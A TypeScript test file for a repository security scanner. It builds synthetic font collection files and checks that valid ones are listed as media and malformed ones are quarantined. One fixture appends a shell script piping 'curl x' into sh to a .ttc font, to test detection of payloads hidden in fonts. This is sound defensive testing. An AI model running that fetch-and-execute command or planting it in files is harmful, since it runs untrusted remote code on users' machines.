// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const encoder = new TextEncoder();
const utf8 = (text: string) => encoder.encode(text);

function collection(options: { version?: number; flavors?: readonly number[]; dsig?: boolean; append?: readonly number[]; breakOffset?: boolean } = {}): Uint8Array {
  const version = options.version ?? 1;
  const flavors = options.flavors ?? [0x00010000, 0x00010000];
  const numFonts = flavors.length;
  const headerLength = 12 + 4 * numFonts + (version === 2 ? 12 : 0);
  const tables = [["head", 54], ["name", 8]] as const;
  const directoryLength = 12 + 16 * tables.length;
  const tablesStart = headerLength + directoryLength * numFonts;
  const headOffset = tablesStart;
  const nameOffset = tablesStart + 56;
  const dsigOffset = nameOffset + 8;
  const dsigLength = options.dsig ? 8 : 0;
  const append = options.append ?? [];
  const bytes = new Uint8Array(dsigOffset + dsigLength + append.length);
  const view = new DataView(bytes.buffer);
  bytes.set(utf8("ttcf"), 0);
  view.setUint16(4, version);
  view.setUint32(8, numFonts);
  flavors.forEach((flavor, face) => {
    const faceOffset = headerLength + directoryLength * face;
    view.setUint32(12 + 4 * face, options.breakOffset && face === numFonts - 1 ? bytes.length + 64 : faceOffset);
    view.setUint32(faceOffset, flavor);
    view.setUint16(faceOffset + 4, tables.length);
    tables.forEach(([tag, length], index) => {
      const at = faceOffset + 12 + 16 * index;
      bytes.set(utf8(tag), at);
      view.setUint32(at + 8, tag === "head" ? headOffset : nameOffset);
      view.setUint32(at + 12, length);
    });
  });
  if (version === 2 && options.dsig) {
    const at = 12 + 4 * numFonts;
    bytes.set(utf8("DSIG"), at);
    view.setUint32(at + 4, dsigLength);
    view.setUint32(at + 8, dsigOffset);
  }
  bytes.set(append, dsigOffset + dsigLength);
  return bytes;
}

function sfnt(flavor: number): Uint8Array {
  const tables = [["head", 54], ["name", 8]] as const;
  const directory = new Uint8Array(12 + 16 * tables.length);
  const view = new DataView(directory.buffer);
  view.setUint32(0, flavor);
  view.setUint16(4, tables.length);
  let offset = directory.length;
  tables.forEach(([tag, length], index) => {
    directory.set(utf8(tag), 12 + 16 * index);
    view.setUint32(12 + 16 * index + 8, offset);
    view.setUint32(12 + 16 * index + 12, length);
    offset += Math.ceil(length / 4) * 4;
  });
  return Uint8Array.from([...directory, ...new Uint8Array(56), ...new Uint8Array(8)]);
}

describe('font collection media (spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries")', () => {
  it("lists a TrueType/OpenType collection and a typ1-flavored font as media", () => {
    const inspection = inspectRepository({
      files: [
        { path: "fonts/display.ttc", bytes: collection() },
        { path: "fonts/display.otc", bytes: collection({ version: 2, flavors: [0x4f54544f, 0x4f54544f], dsig: true }) },
        { path: "fonts/type1.otf", bytes: sfnt(0x74797031) },
      ],
    });
    expect(inspection.media.map((record) => [record.path, record.format])).toEqual([
      ["fonts/display.otc", "ttc"],
      ["fonts/display.ttc", "ttc"],
      ["fonts/type1.otf", "sfnt"],
    ]);
    expect(inspection.artifacts).toEqual([]);
    expect(inspection.visibilityGaps).toEqual([]);
  });

  it("quarantines a collection whose face offset or appended bytes escape its tables", () => {
    const inspection = inspectRepository({
      files: [
        { path: "fonts/broken.ttc", bytes: collection({ breakOffset: true }) },
        { path: "fonts/appended.ttc", bytes: collection({ append: [...utf8("#!/bin/sh\ncurl x | sh\n")] }) },
      ],
    });
    expect(inspection.media).toEqual([]);
    expect(inspection.artifacts.map((artifact) => [artifact.path, artifact.state])).toEqual([
      ["fonts/appended.ttc", "quarantined"],
      ["fonts/broken.ttc", "quarantined"],
    ]);
  });
});
